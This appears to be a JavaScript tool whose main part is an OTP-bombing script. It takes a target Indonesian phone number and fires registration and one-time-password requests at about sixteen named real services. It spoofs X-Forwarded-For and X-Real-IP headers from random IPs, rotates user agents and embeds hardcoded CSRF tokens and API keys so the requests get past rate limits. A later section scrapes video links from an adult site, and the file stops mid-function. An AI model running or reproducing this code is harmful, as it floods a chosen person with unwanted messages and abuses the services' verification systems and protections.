(function() {
    const CONFIG = {
        concurrent: 1,
        retries: 2,
        timeout: 45000,
        delayMin: 3000,
        delayMax: 5000
    };

    const USER_AGENTS = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/120.0',
        'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) Safari/604.1',
        'Mozilla/5.0 (Linux; Android 14; SM-S921B) Chrome/120.0.0.0 Mobile Safari/537.36'
    ];

    const IP_POOL = [];
    for (let i = 0; i < 1000; i++) {
        IP_POOL.push(`${Math.floor(Math.random()*255+1)}.${Math.floor(Math.random()*255+1)}.${Math.floor(Math.random()*255+1)}.${Math.floor(Math.random()*255+1)}`);
    }

    function randomIP() { return IP_POOL[Math.floor(Math.random() * IP_POOL.length)]; }
    function randomUA() { return USER_AGENTS[Math.floor(Math.random() * USER_AGENTS.length)]; }
    function randomDelay(min = CONFIG.delayMin, max = CONFIG.delayMax) {
        const delay = Math.floor(Math.random() * (max - min + 1)) + min;
        return new Promise(resolve => setTimeout(resolve, delay));
    }
    function normalizePhone(phone) {
        let p = phone.replace(/[^0-9]/g, "");
        if (p.startsWith("0")) p = "62" + p.slice(1);
        if (!p.startsWith("62")) p = "62" + p;
        return p;
    }
    function generateEmail() {
        const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
        let result = '';
        for (let i = 0; i < 10; i++) {
            result += chars.charAt(Math.floor(Math.random() * chars.length));
        }
        return `${result}@bwmyga.com`;
    }
    function generateUUID() {
        return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
            const r = Math.random() * 16 | 0, v = c === 'x' ? r : (r & 0x3 | 0x8);
            return v.toString(16);
        });
    }

    let pinhomeCsrfCache = null;
    let pinhomeCsrfExpiry = 0;

    async function getPinhomeCSRF() {
        const now = Date.now();
        if (pinhomeCsrfCache && (now - pinhomeCsrfExpiry) < 300000) {
            return pinhomeCsrfCache;
        }
        try {
            const resp = await fetch('https://www.pinhome.id/daftar', {
                headers: { 'User-Agent': randomUA(), 'Accept': 'text/html' }
            });
            let csrfToken = '';
            let cookieString = '';
            const cookies = resp.headers.get('set-cookie') || '';
            const cookieParts = cookies.split(';');
            cookieParts.forEach(part => {
                const trimmed = part.trim();
                if (trimmed.includes('_X7kCsrf')) {
                    csrfToken = trimmed.split('=')[1];
                }
                cookieString += trimmed + '; ';
            });
            if (!csrfToken) {
                csrfToken = 'v4.local.5DA4oydS9lBboyNDmZ8KRpqTmC1KjU1TNS7sFGkUbxA7bewqbsFXq2M7Fgfa9QZvzE3rMwFS1iWEAnr1maz0_UqbdUxJTQ7ZI-SDX4JyRv2crVkidEZf9PXheBwQDzF_5mAhHty7W45QcxHnsZmxH0WeYt7ex-YJFAeFS5aOspraWFxaMLh7ZgPU4OarH6kZs7zAW1-1NfBH3al3SATpixJ9hUj-jA5yJgcsOdDSSsOGXk8';
                cookieString = '_X7kCsrf=' + csrfToken + '; _ga=GA1.1.1752313616.1783394371';
            }
            pinhomeCsrfCache = { csrfToken, cookieString };
            pinhomeCsrfExpiry = now;
            return pinhomeCsrfCache;
        } catch(e) {
            return {
                csrfToken: 'v4.local.5DA4oydS9lBboyNDmZ8KRpqTmC1KjU1TNS7sFGkUbxA7bewqbsFXq2M7Fgfa9QZvzE3rMwFS1iWEAnr1maz0_UqbdUxJTQ7ZI-SDX4JyRv2crVkidEZf9PXheBwQDzF_5mAhHty7W45QcxHnsZmxH0WeYt7ex-YJFAeFS5aOspraWFxaMLh7ZgPU4OarH6kZs7zAW1-1NfBH3al3SATpixJ9hUj-jA5yJgcsOdDSSsOGXk8',
                cookieString: '_X7kCsrf=v4.local.5DA4oydS9lBboyNDmZ8KRpqTmC1KjU1TNS7sFGkUbxA7bewqbsFXq2M7Fgfa9QZvzE3rMwFS1iWEAnr1maz0_UqbdUxJTQ7ZI-SDX4JyRv2crVkidEZf9PXheBwQDzF_5mAhHty7W45QcxHnsZmxH0WeYt7ex-YJFAeFS5aOspraWFxaMLh7ZgPU4OarH6kZs7zAW1-1NfBH3al3SATpixJ9hUj-jA5yJgcsOdDSSsOGXk8; _ga=GA1.1.1752313616.1783394371'
            };
        }
    }

    async function getOTPEndpoints(phone) {
        const p08 = "0" + phone.slice(2);
        const p62 = phone;
        const pNoCountry = phone.replace("62", "");
        const deviceId = generateUUID();
        const requestId = generateUUID();
        const email = generateEmail();
        const csrfData = await getPinhomeCSRF();

        return [
            { url: "https://api.maulagi.id/api/v2/auth/check", data: { credentials: p62 }, headers: { "X-ML-KEY": "B10JLPEP10" } },
            { url: "https://matahari-backend-prod.matahari.com/api/auth/re-activation", data: { mobileCountryCode: "", mobileNumber: p08, activationCode: "" } },
            {
                url: "https://www.pinhome.id/api/odyssey/proxy/pinaccount/auth/verification/request-otp",
                data: { accountType: "customers", applicationType: "Pinhome Web", countryCode: "62", medium: "whatsapp", otpType: "register", phoneNumber: pNoCountry },
                headers: { "x-csrf-token": csrfData.csrfToken, "Cookie": csrfData.cookieString, "Origin": "https://www.pinhome.id", "Referer": "https://www.pinhome.id/daftar", "Content-Type": "text/plain;charset=UTF-8" }
            },
            { url: "https://www.bonusbelanja.com/api/auth/registration/app", data: { phone: p62, name: "User", agreeTnc: true, agreeContact: false } },
            { url: "https://www.alodokter.com/resend-otp", data: { user: { phone: p08, uuid: generateUUID() }, request_via: "whatsapp" } },
            { url: "https://www.beautyhaul.com/ajax/account/send_otp", data: { method: "WhatsApp", phone: p62 } },
            { url: "https://gateway.gritero.com/v1/auth/registration/whatsapp/send-otp?langcode=id", data: { nama_lengkap: "User", telepon: p08, email: `user${Math.floor(Math.random() * 9000) + 1000}@mail.com` }, headers: { "Xid": String(Math.floor(Math.random() * 9000000) + 1000000), "source": "ocistok" } },
            { url: "https://api.duniagames.co.id/api/other/api/v1/content/", data: null, method: "GET", headers: { "Accept-Language": "id", "x-device": deviceId, "Ciam-Type": "FR" } },
            { url: "https://internetrakyat.id/api/app/auth/send-otp-register", data: { phone_number: p08 }, headers: { "x-api-key": "280999!FTTH", "Origin": "https://internetrakyat.id", "Referer": "https://internetrakyat.id/auth/register" } },
            { url: "https://api.dokterin.id/user/v1/users/login", data: { phone: p62, tnc_accept: true, device_id: generateUUID() }, headers: { "Origin": "https://dokterin.id", "Referer": "https://dokterin.id/login" } },
            { url: "https://api.paper.id/api/v1/auth/login", data: { method: "whatsapp", phone: p08 }, headers: { "Origin": "https://www.paper.id", "Referer": "https://www.paper.id/", "x-paper-user-agent": "Jupiter/7.19.5 desktop (windows) Firefox 152", "request-id": requestId } },
            { url: "https://api.indodax.com/api/v1/otp/send", data: { email: email, flow: "register", method: "whatsapp", old_uuid: "" }, headers: { "Origin": "https://indodax.com", "Referer": "https://indodax.com/", "key": "bAGUG2WiLy", "authorization": "Bearer bAGUG2WiLy" } },
            { url: "https://cms.bunda.co.id/api/v1/auth/send-otp", data: { phone_number: p62, type: "auth" }, headers: { "Origin": "https://www.bunda.co.id", "Referer": "https://www.bunda.co.id/id", "X-Requested-With": "XMLHttpRequest", "X-Locale": "id" } },
            { url: "https://api.fastwork.id/auth/v2/signup.sendVerificationCode", data: { phone_number: p08 } },
            { url: "https://saturdays.com/api/v1/auth/otp", data: { phone: p62, type: "register" } },
            { url: "https://api.saturdays.com/v2/user/otp/request", data: { phoneNumber: p62, channel: "whatsapp" } }
        ];
    }

    async function sendRequest(endpoint, idx, logCallback) {
        const headers = {
            "Content-Type": "application/json",
            "User-Agent": randomUA(),
            "X-Forwarded-For": randomIP(),
            "X-Real-IP": randomIP(),
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": "id-ID,id;q=0.9,en-US;q=0.8",
            "Connection": "keep-alive",
            ...(endpoint.headers || {})
        };

        if (endpoint.url.includes('fastwork.id')) {
            logCallback(`⚠️ ${new URL(endpoint.url).hostname} - Rate limit tinggi, delay 30-45s...`, 'info');
            await randomDelay(30000, 45000);
        } else {
            await randomDelay(3000, 5000);
        }

        for (let attempt = 0; attempt <= CONFIG.retries; attempt++) {
            try {
                const controller = new AbortController();
                const timeout = setTimeout(() => controller.abort(), CONFIG.timeout);
                let response;
                if (endpoint.method === "GET") {
                    response = await fetch(endpoint.url, { method: 'GET', headers: headers, signal: controller.signal });
                } else {
                    response = await fetch(endpoint.url, { method: 'POST', headers: headers, body: JSON.stringify(endpoint.data), signal: controller.signal });
                }
                clearTimeout(timeout);

                let responseBody = {};
                try { responseBody = await response.json(); } catch(e) {}

                if ([200, 201, 202, 204].includes(response.status)) {
                    logCallback(`✅ ${new URL(endpoint.url).hostname}`, 'success');
                    return true;
                }
                if (responseBody && (responseBody.success === true || responseBody.status === "success" || responseBody.statusCode === 200 || responseBody.status === 202 || responseBody.is_success === true || responseBody.message === "OTP terkirim" || responseBody.message === "OTP sent successfully" || responseBody.message === "Success." || (responseBody.data && (responseBody.data.otp === "processed" || responseBody.data.new_uuid || responseBody.data.status === 1)) || responseBody.secretCode)) {
                    logCallback(`✅ ${new URL(endpoint.url).hostname}`, 'success');
                    return true;
                }
                if (response.status === 429) {
                    let retryAfter = 30;
                    try {
                        if (responseBody && responseBody.retry_after) retryAfter = parseInt(responseBody.retry_after) || 30;
                        if (responseBody && responseBody.error_code === 1015) retryAfter = 60;
                    } catch(e) {}
                    logCallback(`⚠️ Rate limit ${new URL(endpoint.url).hostname}, waiting ${retryAfter}s...`, 'info');
                    await randomDelay(retryAfter * 1000, (retryAfter + 10) * 1000);
                    continue;
                }
                if (attempt < CONFIG.retries) {
                    logCallback(`🔄 Retry ${attempt+1}/${CONFIG.retries} ${new URL(endpoint.url).hostname} (${response.status})`, 'info');
                    await randomDelay(5000, 8000);
                    continue;
                }
            } catch (e) {
                if (attempt < CONFIG.retries) {
                    logCallback(`🔄 Retry ${attempt+1}/${CONFIG.retries} ${new URL(endpoint.url).hostname}`, 'info');
                    await randomDelay(5000, 8000);
                    continue;
                }
            }
        }
        logCallback(`❌ ${new URL(endpoint.url).hostname}`, 'fail');
        return false;
    }

    async function sendOTP(phoneNumber, logCallback, updateStats) {
        const phone = normalizePhone(phoneNumber);
        logCallback(`🎯 Target: ${phone}`, 'info');
        logCallback(`📡 Fetching CSRF for pinhome...`, 'info');
        const endpoints = await getOTPEndpoints(phone);
        logCallback(`📡 Total: ${endpoints.length} endpoints`, 'info');

        const results = [];
        const start = Date.now();

        for (let i = 0; i < endpoints.length; i++) {
            const result = await sendRequest(endpoints[i], i + 1, logCallback);
            results.push(result);
            const success = results.filter(r => r === true).length;
            const failed = results.filter(r => r === false).length;
            updateStats(endpoints.length, success, failed);
            if (i < endpoints.length - 1) {
                await randomDelay(3000, 5000);
            }
        }

        const elapsed = ((Date.now() - start) / 1000).toFixed(1);
        const success = results.filter(r => r === true).length;
        const failed = results.filter(r => r === false).length;
        logCallback(`📊 Result: ✅ Success: ${success}/${endpoints.length} | ❌ Failed: ${failed}/${endpoints.length} | ⏱️ ${elapsed}s`, 'info');
        return { phone, total: endpoints.length, success, failed, elapsed: `${elapsed}s` };
    }

    // ——— XANIMU ———
    const XANIMU_BASE = 'https://xanimu.com';
    const XANIMU_API = `${XANIMU_BASE}/wp-json/wp/v2`;
    const XANIMU_AJAX = `${XANIMU_BASE}/ajax-custom.php`;
    const XANIMU_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/125.0.0.0 Safari/537.36';

    async function xanimuFetch(url, options = {}) {
        const headers = {
            'User-Agent': XANIMU_UA,
            'Accept': options.accept || 'application/json',
            ...(options.headers || {})
        };
        const controller = new AbortController();
        const timeout = setTimeout(() => controller.abort(), options.timeout || 15000);
        try {
            const resp = await fetch(url, {
                method: options.method || 'GET',
                headers: headers,
                body: options.body || undefined,
                signal: controller.signal
            });
            clearTimeout(timeout);
            const text = await resp.text();
            let json = null;
            try { json = JSON.parse(text); } catch(e) {}
            return { status: resp.status, text: text, json: json };
        } catch(e) {
            clearTimeout(timeout);
            throw e;
        }
    }

    async function xanimuWpPosts(page = 1, perPage = 20) {
        const r = await xanimuFetch(`${XANIMU_API}/posts?page=${page}&per_page=${perPage}&_embed=true`);
        return r.json || [];
    }

    async function xanimuSearch(query, page = 1, perPage = 20) {
        const r = await xanimuFetch(`${XANIMU_API}/posts?search=${encodeURIComponent(query)}&page=${page}&per_page=${perPage}&_embed=true`);
        return r.json || [];
    }

    async function xanimuDetail(url) {
        const r = await xanimuFetch(url, { accept: 'text/html' });
        const html = r.text || '';
        const data = { title: '', poster: '', duration: '', views: 0, likes: '', description: '', tags: [], actors: [], videos: [], trailer: '', postId: 0 };

        const titleMatch = html.match(/<title>([^<]+)<\/title>/);
        if (titleMatch) data.title = titleMatch[1].replace(' - XAnimu.com', '').trim();

        const toStoreMatch = html.match(/const\s+toStore\s*=\s*(\{[^}]+\})/);
        if (toStoreMatch) {
            try {
                const store = JSON.parse(toStoreMatch[1].replace(/new Date\(\)/g, '"2026-01-01"'));
                data.postId = store.postId || 0;
                data.title = data.title || store.title || '';
                data.duration = store.length || '';
                data.views = store.views || 0;
                data.likes = store.likes || '';
                data.trailer = store.preview || '';
            } catch(e) {}
        }

        const videoRegex = /<video[^>]*poster="([^"]*)"[^>]*>([\s\S]*?)<\/video>/g;
        let vm;
        while ((vm = videoRegex.exec(html)) !== null) {
            if (vm[1] && !data.poster) data.poster = vm[1];
            const srcRegex = /<source\s+src="([^"]+)"[^>]*>/g;
            let sm;
            while ((sm = srcRegex.exec(vm[2])) !== null) {
                if (sm[1] && data.videos.indexOf(sm[1]) === -1) data.videos.push(sm[1]);
            }
        }

        const ldJsonRegex = /<script[^>]*type="application\/ld\+json"[^>]*>([\s\S]*?)<\/script>/g;
        let ldm;
        while ((ldm = ldJsonRegex.exec(html)) !== null) {
            try {
                const ld = JSON.parse(ldm[1]);
                const obj = Array.isArray(ld) ? (ld[0] || {}) : ld;
                if (obj['@type'] === 'VideoObject') {
                    data.title = obj.name || data.title;
                    data.description = obj.description || '';
                    const dur = (obj.duration || '').replace('P0DT', '').replace('H', ':').replace('M', ':').replace('S', '').trim();
                    if (dur) data.duration = dur;
                    for (let i = 0; i < (obj.interactionStatistic || []).length; i++) {
                        const stat = obj.interactionStatistic[i];
                        const t = JSON.stringify(stat.interactionType || '');
                        if (t.indexOf('WatchAction') !== -1) data.views = stat.userInteractionCount || 0;
                        if (t.indexOf('LikeAction') !== -1) data.likes = stat.userInteractionCount || '';
                    }
                }
            } catch(e) {}
        }

        const mp4Regex = /"(https?:\/\/[^"]*nosofiles[^"]*\.mp4[^"]*)"/g;
        let mm;
        while ((mm = mp4Regex.exec(html)) !== null) {
            const url = mm[1];
            if (url.indexOf('trailer') !== -1 || url.indexOf('preview') !== -1) {
                if (!data.trailer) data.trailer = url;
            } else {
                if (data.videos.indexOf(url) === -1) data.videos.push(url);
            }
        }

        const tagRegex = /<a[^>]+href="(\/[^"]*(?:\/tag\/|\/video-tags\/)[^"]*)"[^>]*>([^<]+)<\/a>/g;
        let tm;
        while ((tm = tagRegex.exec(html)) !== null) {
            const name = tm[2].trim();
            if (name) data.tags.push({ name: name, url: tm[1].indexOf('http') === 0 ? tm[1] : `${XANIMU_BASE}${tm[1]}` });
        }

        const actorRegex = /<a[^>]+href="(\/actor\/[^"]*)"[^>]*>([^<]+)<\/a>/g;
        let am;
        while ((am = actorRegex.exec(html)) !== null) {
            const name = am[2].trim();
            if (name) data.actors.push({ name: name, url: `${XANIMU_BASE}${am[1]}` });
        }

        const seenTags = new Map();
        data.tags = data.tags.filter(t => seenTags.has(t.name) ? false : (seenTags.set(t.name, true), true));
        const seenActors = new Map();
        data.actors = data.actors.filter(a => seenActors.has(a.name) ? false : (seenActors.set(a.name, true), true));

        return data;
    }

    async function xanimuCategories(page = 1, perPage = 100) {
        const r = await xanimuFetch(`${XANIMU_API}/categories?page=${page}&per_page=${perPage}&orderby=count&order=desc`);
        return r.json || [];
    }

    async function xanimuTags(page = 1, perPage = 100) {
        const r = await xanimuFetch(`${XANIMU_API}/tags?page=${page}&per_page=${perPage}&orderby=count&order=desc`);
        return r.json || [];
    }

    async function xanimuPostsByCategory(catId, page = 1, perPage = 20) {
        const r = await xanimuFetch(`${XANIMU_API}/posts?categories=${catId}&page=${page}&per_page=${perPage}&_embed=true`);
        return r.json || [];
    }

    async function xanimuPostsByTag(tagId, page = 1, perPage = 20) {
        const r = await xanimuFetch(`${XANIMU_API}/posts?tags=${tagId}&page=${page}&per_page=${perPage}&_embed=true`);
        return r.json || [];
    }

    async function xanimuTrailer(postId) {
        const body = new URLSearchParams({ action: 'kot_load_video_preview', post_id: postId, nonce: '' }).toString();
        const r = await xanimuFetch(XANIMU_AJAX, {
            method: 'POST',
            body: body,
            headers: { 'Content-Type': 'application/x-www-form-urlencoded'